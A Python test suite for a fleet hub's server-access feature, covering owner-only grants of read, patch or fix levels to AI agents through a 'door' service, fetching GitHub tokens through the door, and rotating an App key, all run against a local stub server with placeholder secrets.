"""Server access through the door, the hub's side (owner feature server_access, UI-API.md 1.75, DevOps plan C4): the
server kind, given only by the owner; the refusals of the plan's section 2; a hub with a door asks it for GitHub tokens,
and a hub with no door keeps its own key; the door's record each minute; and the door as one more holder of the
central vault, whose sealed copies wait for the door at its own address."""
import base64
import contextlib
import errno
import grp
import hashlib
import json
import os
from pathlib import Path
import pwd
import re
import shutil
import secrets
import select
import shlex
import socket
import sqlite3
import stat
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.parse
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from unittest.mock import patch

import door_targets
import hub
import leftovers
from test_mobile import PHONE, Devices
from test_servers import OTHER, OWNER, Servers, git

DOOR = "127.0.0.20"             # the door's address in these tests: no machine of the fleet
STEPS = "1. Open https://keys.example.com/new. 2. Click Create key, and copy it into the card."   # a key's details


def load_tests(loader, _tests, _pattern):
    return unittest.TestSuite(cls(name) for cls in (ServerKind, DoorTokens, DoorCalls, StoreKeys, PhoneYes,
                                                    PhoneRecoveryCopy, AppServers, BrowserBoundary,
                                                    OwnerAccessRotation)
                              for name in cls.__dict__ if name.startswith("test_"))


class Access(Servers):
    def setUp(self):
        """The fixture's lead shares the server of vps, and an agent that shares its server holds no server through
        the door (grant_server). So the lead gets a server of its own here, and vps is alone on its own."""
        super().setUp()
        team = self.origin_team()
        team["addresses"]["lead-box"] = "127.0.0.9"
        team["agents"]["lead"]["machine"] = "lead-box"
        self.write_team(team)

    def write_team(self, team):
        (self.kit / "team.json").write_text(json.dumps(team, indent=2) + "\n")
        git("add", "team.json", cwd=self.kit)
        git("commit", "-q", "-m", "earlier owner writes", cwd=self.kit)
        git("push", "-q", "origin", "HEAD", cwd=self.kit)
        hub._revision_cache.update(at=0.0, value=None)
        hub.TEAM = json.loads(json.dumps(team))

    def grant(self, agent="vps", server="web-1", level="read", **extra):
        return self.owner("/ui/servers/grant", **dict(dict(agent=agent, server=server, level=level), **extra))


def refusal(call, target="aws:acme", action="call"):
    """A line of the door's record as the hub read it: the door refused this call, and wrote its hash. A Needs-you
    item with a door_call is held to it (hub.door_card_fits)."""
    n = (hub.q1("SELECT MAX(n) n FROM door_record")["n"] or 0) + 1
    hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why,call) VALUES(?,?,?,?,?,?,?,?,?)",
          (n, float(n), "vps", target, action, "refused", "refused", "the door's words", call))
    return call


def run_card(host="web-1", script="mv /srv/app/uploads /srv/app/uploads-old\n", **more):
    """The fields of the door's card of one refused run, with its line in the door's record."""
    call = refusal(hub.door_call_hash(host, "run", [], script.encode()), host, "run")
    return dict({"title": f"Run one root script on {host}?", "why": "Vps must move the uploads folder of its app.",
                 "what_to_do": f"Answer Run it once, or Full access on {host}", "door_call": call, "door_host": host,
                 "door_script": script}, **more)


class ServerKind(Access):

    def test_the_owner_s_mac_gets_a_new_mark_for_each_change_of_its_work_and_none_for_a_read(self):
        """GET /ui/state's owner_work (R22): the Mac starts its door round, its access key and its vault's work when a
        mark changes, and never on its three-second read. A bug here: a grant, a rename, a key card, a new server or a
        pool statement that the owner's key owes gives the same mark, and that work waits for the next hour; or a mark
        changes with nothing to do, and the Mac runs SSH on each read."""
        first = self.request(source=OWNER)[1]["owner_work"]
        self.assertEqual(self.request(source=OWNER)[1]["owner_work"], first)
        self.assertEqual(set(first), {"servers"}, "no door, and no reading of a central vault yet")
        team = json.loads(json.dumps(hub.TEAM))
        team["door"] = {"address": DOOR, "credentials": {"hetzner:main": {"agents": ["vps"], "secret": "bws://one"}}}
        # A hub that started has not read its vault yet, so it does not know the door's pin: no door mark, which the
        # Mac keeps as it was (OwnerSigningFacts.kept), so that a start of the hub starts no door round for nothing.
        with patch.dict(hub.CENTRAL, status=None, error=None):
            self.assertNotIn("door", hub.owner_work(team))
        with patch.dict(hub.CENTRAL, status=None, error="no central vault answers on this hub"):
            door = hub.owner_work(team)["door"]
            self.assertEqual(hub.owner_work(json.loads(json.dumps(team)))["door"], door)
            changes = {"a grant": lambda t: t["agents"]["vps"].update(servers={"web-1": "fix"}),
                       "a repository": lambda t: t["agents"]["vps"].update(repos={"acme/web": "write"}),
                       "a rename": lambda t: t["agents"].update(renamed=t["agents"].pop("vps")),
                       "a key card": lambda t: t["door"]["credentials"]["hetzner:main"].update(agents=["vps", "lead"]),
                       "a key card's new key": lambda t: t["door"]["credentials"]["hetzner:main"].update(
                           secret="bws://two"),
                       "the rollout": lambda t: t["door"].update(rollout=True),
                       "a GitOps target": lambda t: t["door"].update(gitops={"acme/ops": {"sync": "pull",
                                                                                         "agents": ["vps"]}}),
                       "a hold": lambda t: t["door"].update(holds={"web-1": "parts"})}
            for what, change in changes.items():
                changed = json.loads(json.dumps(team))
                change(changed)
                self.assertNotEqual(hub.owner_work(changed)["door"], door, what)
            quiet = json.loads(json.dumps(team))
            quiet["agents"]["vps"]["title"] = "Another title"
            self.assertEqual(hub.owner_work(quiet), hub.owner_work(team), "a change that no owner-key work reads")
            pinned = {"pins": {hub.DOOR_PIN: {"recipient": "age1" + "q" * 58}}}
            with patch.dict(hub.CENTRAL, status=pinned, error=None):
                self.assertNotEqual(hub.owner_work(team)["door"], door, "the door's pin in the central vault")
        bigger = json.loads(json.dumps(team))
        bigger["addresses"]["web-9"] = "127.0.0.99"
        self.assertNotEqual(hub.owner_work(bigger)["servers"], hub.owner_work(team)["servers"], "a new server")
        view = {"central": {"ok": True, "recipient": "age1sample", "recovery": "age1recovery", "source": "a" * 64,
                            "pins": {"web-1": {"recipient": "age1web", "at": 1.0}}, "pool": [], "grants": []},
                "program": "a" * 64, "read_at": 10.0,
                "machines": [{"machine": "web-1", "broker_recipient": "age1web", "pinned": "age1web",
                              "kept_pin_at": 5.0}]}
        with hub.LOCK, patch.object(hub, "central_pool_due", return_value=[]) as due:
            mark = hub.owner_vault_mark(view)
            later = dict(view, read_at=99.0, machines=[dict(view["machines"][0], kept_pin_at=6.0)])
            self.assertEqual(hub.owner_vault_mark(later), mark, "only time changed")
            due.return_value = [{"login": "bws://sample", "in": True}]
            self.assertNotEqual(hub.owner_vault_mark(view), mark, "the owner's key owes a pool statement")
            due.return_value = []
            joined = dict(view, machines=view["machines"] + [{"machine": "web-2", "broker_recipient": "age1two",
                                                              "pinned": None, "kept_pin_at": None}])
            self.assertNotEqual(hub.owner_vault_mark(joined), mark, "a new server's vault key waits for its pin")
            self.assertNotEqual(hub.owner_vault_mark(dict(view, program="b" * 64)), mark, "a release's new vault.py")

    def test_the_owner_gives_read_and_fix_and_takes_it_back(self):
        status, receipt = self.grant(level="read")
        self.assertEqual(status, 200, receipt)
        self.assertEqual({k: receipt[k] for k in ("agent", "server", "level", "mode", "changed")},
                         {"agent": "vps", "server": "web-1", "level": "read", "mode": "fix", "changed": True})
        self.assertEqual(self.origin_team()["agents"]["vps"]["servers"], {"web-1": "read"})
        self.assertEqual(hub.resource_recorded("server:web-1", "vps"), "read")
        status, receipt = self.grant(level="fix")
        self.assertEqual((status, receipt["level"]), (200, "fix"))
        status, receipt = self.grant(server="mac-studio", level="read")
        self.assertEqual(receipt["mode"], "rule-only")           # a machine of the fleet: rule calls only
        self.assertEqual(self.grant(server="mac-studio", level="fix")[0], 409)     # Studio runs there (owner API 1.336)
        status, receipt = self.grant(level=None)
        self.assertEqual((status, receipt["changed"]), (200, True))
        self.assertEqual(self.origin_team()["agents"]["vps"]["servers"], {"mac-studio": "read"})
        self.assertEqual(hub.resource_recorded("server:web-1", "vps"), None)
        # The Door gets both the current cap and the recorded end while every owner client is closed, and each old
        # name of an agent that the owner renamed, also over two renames, but not one whose agent is gone.
        # A name that a later job gave another agent is that agent's again: "reused" became vps, and then a new
        # agent named "reused" came, which the owner removed since.
        jobs = (("rename", "mid", "first"), ("rename", "vps", "mid"), ("rename", "nobody-now", "older"),
                ("rename", "vps", "reused"), ("install", "reused", None))
        for kind, agent, was in jobs:
            hub.q("INSERT INTO server_jobs(server,kind,agent,runtime,state,created,updated,was) VALUES(?,?,?,?,?,?,?,?)",
                  ("web-1", kind, agent, "claude", "done", 1.0, 1.0, was))
        # vps keeps the OS user of its first name, which the door matches with what its operator box answers
        with patch.dict(hub.TEAM, door={"address": DOOR}), patch.dict(hub.TEAM["agents"]["vps"], user="fleet-first"):
            self.assertEqual(self.request("/door/peer-policy", source=OTHER)[0], 403)
            status, policy = self.request("/door/peer-policy", source=DOOR)
            self.assertEqual(status, 200)
            self.assertEqual(policy["servers"]["vps"], {"mac-studio": "read", "web-1": None})
            self.assertEqual(policy["renamed"], {"first": "vps", "mid": "vps"})
            self.assertEqual(policy["users"], {"vps": "fleet-first"})
            self.assertEqual(policy["addresses"]["lead"], "127.0.0.9", "the address of the server lead-box")
        # The Access page shows nothing new: the app gives a server by its business tag (plan C5, "Yes, by business")
        view = self.request("/ui/resources?db=test-generation", source=OWNER)[1]
        self.assertNotIn("server", [k["kind"] for k in view["kinds"]])
        self.assertFalse([r for r in view["resources"] if r["id"].startswith("server:")])
        self.assertEqual(hub.resource_holders("server", "mac-studio"), [{"agent": "vps", "level": "read"}])

    def test_the_refusals_of_the_owner_route(self):
        self.assertEqual(self.grant(agent="nobody")[0], 404)
        status, answer = self.grant(agent="manager", server="hub")      # the manager's own server: free root there
        self.assertEqual(status, 409)
        self.assertIn("own server", answer["error"])
        status, answer = self.grant(server="vps")
        self.assertEqual((status, answer["error"]), (409, "vps is Vps's own server, where it has free root with no "
                                                          "door."))
        self.assertEqual(self.grant(level="root")[0], 400)
        self.assertEqual(self.grant(server="Web 1")[0], 400)
        self.assertEqual(self.grant(note="x")[0], 400)

    def test_only_the_owner_gives_a_server(self):
        """The manager's words for a server say what is true of this fleet: with a door, the owner's app gives it by
        its business, to its DevOps agent alone; with no door, nobody gives a server outside the fleet, and the manager
        names no page of the app for it, in grant_access, in the route of an ask with no level and in a Needs-you
        item's check (a report of 2 December 2026: a manager with no door sent the owner to a Settings page that has
        no such step, and to tag the server)."""
        no_door = "This fleet has no door, so nobody can give web-1 to an agent"
        self.assertIn(no_door, hub.grant_check("vps", "server:web-1", "read"))
        self.assertIn(no_door, hub.access_route("studio", "server:web-1", "manager"))
        self.assertNotIn("raise a Needs-you item", hub.access_route("studio", "server:web-1", "manager"))
        self.assertIn(no_door, hub.card_access("server:web-1", "fix", "manager"))
        self.assertNotIn("Tailscale tag", hub.card_access("server:web-1", "fix", "manager"))
        self.grant(level="read")            # a holder of an earlier record still takes the work, with or without a door
        self.assertIn("the owner's alone to give", hub.grant_check("vps", "server:web-1", "read"))
        with patch.dict(hub.TEAM, door={"address": DOOR, "port": 8766}):
            self.assertIn("and to no other agent, the manager neither", hub.grant_check("lead", "server:db-9", "read"))
        status, answer = self.owner("/ui/resources/take", resource="server:web-1", agent="vps")
        self.assertEqual(status, 409)
        self.assertIn("Founderizer gives server access only to the DevOps agent for the business identified by the "
                      "server’s private network tag", answer["error"])
        status, answer = self.owner("/ui/resources", resource="server:web-1", policy={"max": "read"},
                                    base_sha256=self.team_sha())
        self.assertEqual(status, 400, answer)
        self.assertIn("Only the owner can grant access to server 'server:web-1'", answer["error"])

    def test_an_ask_for_a_server_names_the_agent_that_holds_it(self):
        """The door-modes proposal, step 1: server:<name> is a name of needs_access, and the hub's route names the
        agent that holds the server and gives it the work, never the owner a step by hand."""
        self.grant(agent="vps", server="web-1", level="fix")
        self.assertEqual(hub.access_needed("server:web-1", "fix"), ("server:web-1", "fix"))
        with self.assertRaisesRegex(hub.ToolError, r"tool:<MCP server> or server:<name>\. "):
            hub.access_needed("server", None)
        line = hub.access_route("studio", "server:web-1", "manager", "fix")
        self.assertIn("Held now by vps (fix): vps can do this part of the work", line)
        self.assertIn("give that part to vps with create_task", line)
        self.assertIn("Give the work on web-1 to the agent that holds it, which does it through the door, and raise "
                      "no Needs-you item that asks the owner to do the step by hand.", line)
        self.assertNotIn("Servers group", line)

    def test_team_json_takes_servers_of_a_worker_a_lead_or_the_manager_and_never_its_own(self):
        team = self.origin_team()
        team["agents"]["manager"]["servers"] = {"web-1": "fix"}     # version 1.122: until its business has a DevOps agent
        hub.validate_team(team)
        team["agents"]["manager"]["servers"] = {"hub": "fix"}
        with self.assertRaisesRegex(ValueError, "free root on its own server"):
            hub.validate_team(team)
        team = self.origin_team()
        team["agents"]["vps"]["servers"] = {"vps": "fix"}
        with self.assertRaisesRegex(ValueError, "free root on its own server"):
            hub.validate_team(team)
        team["agents"]["vps"]["servers"] = {"web-1": "admin"}
        with self.assertRaisesRegex(ValueError, "read, patch or fix"):
            hub.validate_team(team)

    def linux(self, *servers):
        """These servers of the fixture are Linux servers of the fleet, by team.json's own record."""
        team = self.origin_team()
        team["servers"] = dict(team.get("servers") or {}, **{name: {"kind": "linux", "user": "fleet"} for name in servers})
        self.write_team(team)

    def test_a_machine_of_the_fleet_is_held_at_patch_and_its_holder_s_own_server_too(self):
        """The fleet's own servers through the door (the owner, 17 November 2026, after three of them ran out of
        memory and each time a card asked him for a root command: "someone should probably have root, I dont want to
        be doing devops work on the fleet!"). The owner's app records them for one agent at patch: fixed root forms,
        and no command of the agent's own, so such a holding is no Fix, and the server still takes a new agent."""
        self.linux("vps")
        self.assertEqual(hub.fleet_machines(hub.TEAM), {"hub": hub.TEAM["addresses"]["hub"],
                                                        "vps": hub.TEAM["addresses"]["vps"]})    # no Mac, no unknown
        status, receipt = self.grant(agent="lead", server="vps", level="patch")
        self.assertEqual((status, receipt.get("level"), receipt.get("mode")), (200, "patch", "rule-only"), receipt)
        self.assertEqual(self.grant(agent="lead", server="hub", level="patch")[0], 200)
        self.assertEqual(self.origin_team()["agents"]["lead"]["servers"], {"hub": "patch", "vps": "patch"})
        self.assertEqual(hub.resource_recorded("server:vps", "lead"), "patch")
        self.assertEqual((hub.fix_holders(hub.TEAM, "vps"), hub.fix_holders(hub.TEAM, "hub")), ([], []))
        self.assertEqual(hub.door_callers_at(hub.TEAM, "lead-box"), ["lead"])       # the door knows it by its server
        view, servers = self.servers()
        self.assertNotIn("fix_holder", servers["vps"]["why"])
        self.assertIn("door_caller", servers["lead-box"]["why"])
        self.assertEqual(view["apps"], [])              # nothing new on the Servers page: no row, no mode menu
        hub.validate_team(self.origin_team())
        # its own server: the 13 November incident was on the DevOps agent's own server
        self.linux("vps", "lead-box")
        status, receipt = self.grant(agent="lead", server="lead-box", level="patch")
        self.assertEqual((status, receipt.get("mode")), (200, "rule-only"), receipt)
        status, answer = self.grant(agent="lead", server="lead-box", level="fix")
        self.assertEqual((status, answer["error"]), (409, "lead-box is Lead's own server, where it has free root with "
                                                          "no door."))
        # Fix is root: never on a server where an agent runs, the manager's own among them (owner API 1.336; the
        # security read of 22 November 2026), which would reach that agent's key
        for server in ("vps", "hub"):
            status, answer = self.grant(agent="lead", server=server, level="fix")
            self.assertEqual(status, 409, answer)
            self.assertIn(f"on {server}: Fix, which is root there, goes only to a server where no agent runs.",
                          answer["error"])
        # patch is the level of a machine of the fleet, and of no other host
        for server in ("web-1", "mac-studio"):
            status, answer = self.grant(agent="lead", server=server, level="patch")
            self.assertEqual(status, 409, answer)
            self.assertIn("is no Linux server of the fleet: patch is the level of a server that runs agents", answer["error"])
        self.assertEqual(self.grant(agent="lead", server="vps", level="root")[0], 400)
        # the hub's own server on a Mac is no fleet server: the host's root helper is for Linux
        with patch.object(hub, "server_kind_of", lambda team, name: "mac" if name == "hub" else "linux"):
            self.assertNotIn("hub", hub.fleet_machines(hub.TEAM))
            self.assertEqual(self.grant(agent="lead", server="hub", level="patch")[0], 409)
        # what the agent and its colleagues read
        text = hub.holdings_start_text("lead")
        self.assertIn("hub (patch), lead-box (patch), vps (patch); at patch", text)
        self.assertIn("at patch, a machine of the fleet, the fixed root forms only, with `ops <server> health`, which "
                      "says why it failed or is slow; the door's own server with `ops door:self <read>`, and a wrong "
                      "read name lists the reads", text)        # else no round of the holder knows door:self
        self.assertNotIn("look --content", text)
        self.assertIn("servers through the door hub (patch)", hub.colleague_line("lead"))
        # this fleet has no door, so no agent gets such a server, and the hub's words are the ones of before
        self.assertFalse(hub.fleet_server("vps"))
        self.assertEqual(self.grant(agent="lead", server="vps", level=None)[0], 200)
        self.assertIn("raise a Needs-you item and say what the work needs it for",
                      hub.access_route("studio", "server:vps", "manager"))
        self.assertNotIn("door_fleet", hub.access_route("studio", "server:vps", "manager", "fix"))
        # a server outside the fleet that no agent holds: with no door, nobody gives it
        self.assertIn("This fleet has no door, so nobody can give web-1",
                      hub.grant_check("vps", "server:web-1", "read"))
        # a Fix of before on a server where an agent runs, which no grant gives now: the manager hears of it once, to
        # ask the owner (the validator's S3 of 24 November 2026). The bug: such root stays and nobody is told
        team = self.origin_team()
        team["agents"]["lead"]["servers"] = {"vps": "fix"}
        self.write_team(team)
        said = []
        with patch.object(hub, "emit", lambda agent, kind, text, *a, **k: said.append((agent, text)) or 1):
            for _ in range(2):
                hub.keys_and_roots_told(hub.TEAM, hub.manager_name())
        told = [(agent, text) for agent, text in said if "holds Fix on vps" in text]
        self.assertEqual(len(told), 1, said)
        self.assertEqual(told[0][0], hub.manager_name())
        self.assertIn("root on vps reaches their keys", told[0][1])

    def test_a_machine_that_leaves_or_gets_another_name_takes_its_patch_holding_with_it(self):
        """A holding at patch names a machine of the fleet. Remove server, a machine's new Tailscale name and a restore
        onto another machine change the fleet's machines, and each of them was refused while the holder still had
        that server (found by both reviewers of this change): the holding goes with the machine's name, and the
        owner's app records it again under the name that it reads."""
        self.joined("box", "linux", source=OTHER, user="fleet")
        self.linux("vps")
        for server in ("box", "vps", "hub"):
            self.assertEqual(self.grant(agent="lead", server=server, level="patch")[0], 200, server)
        self.assertEqual(self.grant(agent="lead", server="web-1", level="fix")[0], 200)
        # Remove server
        status, receipt = self.owner("/ui/servers/box/remove", base_sha256=self.team_sha())
        self.assertEqual(status, 200, receipt)
        self.assertEqual(self.origin_team()["agents"]["lead"]["servers"], {"hub": "patch", "vps": "patch", "web-1": "fix"})
        self.assertIsNone(hub.resource_recorded("server:box", "lead"))
        # a machine's new name: the holding under the old name goes, and every other one stays
        team = hub.renamed_machine_team(self.origin_team(), "vps", "vps-2")
        self.assertEqual(team["agents"]["lead"]["servers"], {"hub": "patch", "web-1": "fix"})
        hub.validate_team(team)
        # a restore onto a hub whose machines have other names: only the holdings on machines of that fleet stay
        copy = self.origin_team()
        copy["addresses"]["old-box"] = "127.0.0.77"
        copy["agents"]["lead"]["servers"]["old-box"] = "patch"
        with patch.dict(hub.TEAM["addresses"], {"old-box": "127.0.0.77"}):
            kept = json.loads(hub.restored_team({"config": {"team.json": json.dumps(copy)}}))
        self.assertEqual(kept["agents"]["lead"]["servers"]["old-box"], "patch")
        here = dict(hub.TEAM["addresses"])
        del here["vps"]
        with patch.dict(hub.TEAM, {"addresses": here}):
            other = dict(copy, addresses={k: v for k, v in copy["addresses"].items() if k != "old-box"})
            restored = json.loads(hub.restored_team({"config": {"team.json": json.dumps(other)}}))
        self.assertNotIn("old-box", restored["agents"]["lead"]["servers"])
        self.assertEqual(restored["agents"]["lead"]["servers"]["web-1"], "fix")
        # a holding at patch on a host that is no machine is never a row of the servers for apps
        team = self.origin_team()
        team["agents"]["lead"]["servers"]["ghost-9"] = "patch"
        hub.validate_team(team)
        self.assertEqual([row["name"] for row in hub.app_servers_view(team)], ["web-1"])

    def test_a_move_onto_a_server_that_the_agent_holds_at_patch_keeps_that_holding(self):
        self.joined("box", "linux", source=OTHER, user="fleet")
        self.assertEqual(self.grant(agent="lead", server="box", level="patch")[0], 200)
        status, receipt = self.owner("/ui/team/agents/lead/move", base_sha256=self.team_sha(), server="box")
        self.assertEqual(status, 200, receipt)
        self.assertEqual(self.origin_team()["agents"]["lead"]["servers"], {"box": "patch"})

    def test_no_new_agent_and_no_move_onto_a_server_where_another_holds_fix(self):
        self.joined("box", "linux", source=OTHER, user="fleet")
        self.grant(agent="vps", server="box", level="fix")
        status, answer = self.add_agent("box", "scout", "codex")
        self.assertEqual(status, 409)
        self.assertIn("Vps holds Fix on box".lower(), answer["error"].lower())
        # lead, which has no Mac browser or screen (one OS user for each agent: those stay on a Mac)
        status, answer = self.owner("/ui/team/agents/lead/move", base_sha256=self.team_sha(), server="box")
        self.assertEqual(status, 409, answer)
        self.assertIn("holds Fix on box", answer["error"])

    def test_a_move_onto_a_server_it_holds_drops_that_grant(self):
        self.joined("box", "linux", source=OTHER, user="fleet")
        self.grant(agent="lead", server="box", level="fix")
        status, receipt = self.owner("/ui/team/agents/lead/move", base_sha256=self.team_sha(), server="box")
        self.assertEqual(status, 200, receipt)
        self.assertNotIn("servers", self.origin_team()["agents"]["lead"])

    def test_the_start_text_names_the_servers_and_ops(self):
        self.grant(level="fix")
        text = hub.holdings_start_text("vps")
        self.assertIn("servers through the door, each with `ops <server> <action>`", text)
        self.assertIn("web-1 (fix)", text)
        # incident intake, part 3: the holder at Fix reads the server's files itself, and its start says so
        self.assertIn("at fix, `ops <server> look --content <script>` reads its files and its apps' logs", text)
        self.grant(level="read")
        text = hub.holdings_start_text("vps")
        self.assertIn("web-1 (read)", text)
        self.assertNotIn("look --content", text)
        self.grant(level="fix")
        # and its colleagues read who holds the server, so that server work goes to it (the start's list of colleagues, hub.team_start_text)
        self.assertIn("servers through the door web-1 (fix)", hub.colleague_line("vps"))
        self.assertNotIn("servers through the door", hub.colleague_line("studio"))


class StubDoor(BaseHTTPRequestHandler):
    """A door on this machine: what the hub sends, and the answers of the test. skew: the seconds by which its clock is
    ahead of the hub's, in the Date of its answers."""
    calls, answers, skew = [], {}, 0

    def log_message(self, *a):
        pass

    def date_time_string(self, timestamp=None):         # skew None: a Date that says no time
        return "no time" if StubDoor.skew is None else super().date_time_string(time.time() + StubDoor.skew)

    def reply(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = json.loads(self.rfile.read(n)) if n else None
        StubDoor.calls.append((self.command, self.path, self.headers.get("Authorization"), body))
        found = StubDoor.answers.get(self.path.split("?")[0], (404, {}))
        status, answer = found(body) if callable(found) else found      # an answer by what the hub asks about
        raw = json.dumps(answer).encode()
        self.send_response(status)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    do_GET = do_POST = reply


class DoorTokens(Access):
    """A hub with a door asks it for GitHub tokens, with its first secret; a hub with no door keeps its own key."""

    def setUp(self):
        super().setUp()
        self.httpd = ThreadingHTTPServer(("127.0.0.1", 0), StubDoor)
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()
        self.addCleanup(self.httpd.server_close)
        self.addCleanup(self.httpd.shutdown)
        StubDoor.calls, StubDoor.answers, StubDoor.skew = [], {}, 0
        secrets = self.root / "door.json"
        secrets.write_text(json.dumps({"token": "token-secret", "record": "record-secret"}))
        hub.CFG["door_secrets"] = str(secrets)
        self.addCleanup(hub.CFG.pop, "door_secrets", None)
        team = self.origin_team()
        team["door"] = {"address": DOOR, "port": 8766}
        self.write_team(team)
        real = hub.door_call

        def to_stub(conf, method, path, secret, body=None, **more):
            return real(dict(conf, address="127.0.0.1", port=self.httpd.server_port), method, path, secret, body,
                        **more)
        patcher = patch.object(hub, "door_call", to_stub)
        patcher.start()
        self.addCleanup(patcher.stop)

    OLD, NEW = "bws://00000001-0000-4000-8000-000000000000", "bws://00000002-0000-4000-8000-000000000000"
    PAGE, PRINTED = "https://github.com/settings/apps/fleet-app", "SHA256:" + "A" * 43 + "="

    def two_keys(self):
        """The two App keys as the Mac app registers them (GitHubAppKey.place): the old one under the owner's plain
        name and its successor under a name of its own, each through Add secret's hub step, and both held by the door.
        A rule of the hub for a key's name that refuses the successor's name fails here. The central vault answers,
        and the owner signed both grants for the door."""
        central = patch.dict(hub.CENTRAL, dict(hub.CENTRAL_START, read_at=hub.now(), status={
            "recovery": "age1" + "e" * 58,
            "grants": [{"login": ref, "agent": "door", "machine": "door"} for ref in (self.OLD, self.NEW)]}),
            clear=True)
        central.start()
        self.addCleanup(central.stop)
        for ref, name in ((self.OLD, "GITHUB_APP_ACME_KEY"), (self.NEW, "GITHUB_APP_ACME_2_KEY")):
            status, said = self.owner("/ui/secrets/add", login=ref, title=name, kind="api_key", env=name,
                                      fingerprints=[])
            self.assertEqual((status, said.get("changed")), (200, True), said)
            self.assertEqual(self.owner("/ui/secrets/grant", login=ref, agent="door", grant="use")[0], 200)

    def keys(self, old_signs=None, new_signs=True, skew=0, in_use=None, in_use_status=200, **old):
        """The door's answer to each POST /github/key from now on, by the reference that the hub asks about: the old
        key, or with no reference the key in use, which is the one that the door's file names. old: other fields of
        the answer about the old key, and in_use of the answer about the key in use. skew: the seconds by which the
        door's clock is ahead. old_signs None: the door does not answer, as when GitHub does not say; in_use_status:
        the status of the answer about the key in use alone."""
        StubDoor.skew = skew
        if old_signs is None:
            StubDoor.answers["/github/key"] = (502, {"error": "GitHub did not say whether it takes the App key (500)"})
            return

        def answer(body):
            ref = body.get("ref") or self.NEW
            found = {"used": [self.NEW], "ref": ref, "signs": old_signs if ref == self.OLD else new_signs,
                     "fingerprint": self.PRINTED if ref == self.OLD else "SHA256:" + "B" * 43 + "="}
            found.update(old if ref == self.OLD else in_use or {})
            return (200 if ref == self.OLD else in_use_status), \
                dict(found, owner="acme", page=self.PAGE) if found["signs"] else found
        StubDoor.answers["/github/key"] = answer

    def test_a_task_session_s_tokens_come_from_the_door(self):
        StubDoor.answers["/github/token"] = (200, {"tokens": [{"token": "ghs_" + "a" * 36, "expires_at": "x",
                                                               "access": "write", "repos": ["acme/web"]}],
                                                   "errors": [{"repos": ["acme/ops"], "error": "no grant"}]})
        tokens, errors = hub.github_tokens({"acme/web": "write", "acme/ops": "write"}, "vps")
        self.assertEqual(([t["repos"] for t in tokens], errors[0]["repos"]), ([["acme/web"]], ["acme/ops"]))
        method, path, auth, body = StubDoor.calls[0]
        self.assertEqual((method, path, auth, body), ("POST", "/github/token", "Bearer token-secret",
                                                      {"agent": "vps", "repos": {"acme/web": "write",
                                                                                 "acme/ops": "write"}}))

    def test_the_app_key_that_the_hub_held_gets_a_successor_then_goes(self):
        """Plan 13, item 4 (the coordinator's yes of 7 November 2026): nothing starts before the first task session's
        tokens through the door worked. Then the manager hears the first item, the GitHub App rows show their form
        while it is open, the hub closes it when the door makes tokens with a new key, the manager hears the second
        item with the old key's fingerprint, and the hub closes that one when GitHub refuses the old key. An answer
        closes an item before its step is done ("Done" before the key is saved, the owner's case of 19 November 2026),
        and the form goes with it: the manager hears at the next look to raise it again, and a day after the hub's
        word for a step whose item it never raised, also when the old key was deleted first; never while an item is
        open. An item belongs to the step in which it was raised. A 401 for the old key closes the second item only
        at the second look in a row in which the key in use signs, the key under the old reference is the old one and
        the door's clock is near the hub's; at the twelfth such look in a row the hub takes the old key back from the
        door and out of the list of secrets, in one commit, and the successor stays."""
        def told(words):
            return [r["text"] for r in hub.q("SELECT text FROM events WHERE agent='manager' AND text LIKE ?",
                                             (f"%{words}%",))]

        def renew():
            return self.request("/ui/team?db=test-generation", source=OWNER)[1]["github"]["renew"]
        patcher = patch.dict(hub.DOOR_RENEW, {"at": 0.0, "form": 0.0})
        patcher.start()
        self.addCleanup(patcher.stop)
        (self.root / "door.json").write_text(json.dumps({"token": "token-secret", "record": "record-secret",
                                                         "app_id": "12345"}))
        old, new, page, printed = self.OLD, self.NEW, self.PAGE, self.PRINTED
        StubDoor.answers["/github/key"] = (200, {"used": [old], "ref": old, "fingerprint": printed, "signs": True,
                                                 "owner": "acme", "page": page})
        t0 = hub.now()
        self.assertIsNone(hub.door_renew(t0))
        self.assertEqual(StubDoor.calls, [])             # the first real task session's tokens come first
        alone = next(n for n, a in sorted(hub.TEAM["agents"].items())       # no agent key needed on its machine
                     if a.get("role") in ("worker", "lead") and not hub.shared_machine(n))
        team = self.origin_team()
        team["agents"][alone]["repos"] = {"acme/web": "write"}
        self.write_team(team)
        StubDoor.answers["/github/token"] = (200, {"tokens": [{"token": "ghs_" + "a" * 36, "expires_at": "x",
                                                               "access": "write", "repos": ["acme/web"]}],
                                                   "errors": []})
        status, got = self.request(f"/helper/integrations/{alone}", {},
                                   source=hub.TEAM["addresses"][hub.TEAM["agents"][alone]["machine"]])
        self.assertEqual(status, 200, got)
        self.assertTrue(hub.kv_get("door_first_token"))
        self.assertIsNone(hub.door_renew(t0))            # no Mac app that shows the form has read the door's view yet
        self.assertEqual(self.request("/ui/door?db=test-generation&renew=form", source=OWNER)[0], 200)
        state = hub.door_renew(t0)
        self.assertEqual((state["step"], state["old"], state["page"]), ("ask", old, page))
        self.assertEqual(StubDoor.calls[-1][1:], ("/github/key", "Bearer token-secret", {"app_id": "12345"}))
        asked = told('click "New key"')[0]              # the clicks of GitHub's page, read on 20 November 2026
        self.assertIn('github_key "acme"', asked)
        self.assertIn(f'on {page}, click "Credentials" in the left menu, open the tab "Key pairs"', asked)
        self.assertIn('click "Replace"', asked)         # the form's button while the hub has an App through the door
        self.assertIs(renew(), False)                    # no item yet, so no form
        with self.assertRaisesRegex(hub.ToolError, "no options"):
            hub.t_raise_needs_you("manager", {"title": "A new key", "why": "w", "what_to_do": "d",
                                              "github_key": "acme", "options": ["Done", "No"]})
        with self.assertRaisesRegex(hub.ToolError, "github_key is the GitHub account"):
            hub.t_raise_needs_you("manager", {"title": "A new key", "why": "w", "what_to_do": "d",
                                              "github_key": "other"})
        said = hub.t_raise_needs_you("manager", {"title": "A new key for your GitHub App", "why": "The hub held the "
                                                 "old one.", "what_to_do": f"On {page}, click New key",
                                                 "github_key": "acme"})
        self.assertIn("closes", said)
        first = hub.q1("SELECT max(id) AS id FROM needs")["id"]
        self.assertIs(renew(), True)
        self.assertIsNone(hub.door_renew(t0 + 10))       # one look each DOOR_RENEW_EVERY
